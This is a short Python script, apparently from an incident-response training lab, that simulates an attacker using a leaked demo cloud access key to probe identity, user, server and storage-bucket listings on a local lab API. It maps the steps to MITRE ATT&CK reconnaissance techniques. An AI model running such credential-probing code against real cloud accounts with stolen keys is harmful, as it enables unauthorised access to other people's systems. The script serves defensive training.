"""SIMULATED attacker: uses the stolen (leaked) access key to see what it can do.
This is reconnaissance (MITRE ATT&CK T1087.004 / T1580 / T1619)."""
import json, sys, urllib.request, urllib.error

STOLEN_KEY_ID = "LABKIRDEMOSTOLEN0001"          # leaked in a public GitHub commit
STOLEN_SECRET = "stolen-secret-demo"

CALLS = [("sts:GetCallerIdentity", "who am I?"),
         ("iam:ListUsers", "list all users"),
         ("ec2:DescribeInstances", "list all servers"),
         ("s3:ListBuckets", "list all storage buckets")]


def api(action):
    req = urllib.request.Request("http://ir-demo-cloudapi:8000/api", method="POST",
                                 data=json.dumps({"Action": action}).encode(),
                                 headers={"Content-Type": "application/json", "User-Agent": "attacker-toolkit/1.0",
                                          "X-Access-Key-Id": STOLEN_KEY_ID, "X-Secret-Access-Key": STOLEN_SECRET})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


print(f"ATTACKER: trying the stolen key {STOLEN_KEY_ID} ...\n")
for action, why in CALLS:
    code, body = api(action)
    if code == 200:
        print(f"  {action:<24} ({why:<26}) -> SUCCESS  {json.dumps(body)}")
    else:
        print(f"  {action:<24} ({why:<26}) -> {body['Error']['Code']}")
sys.exit(0)
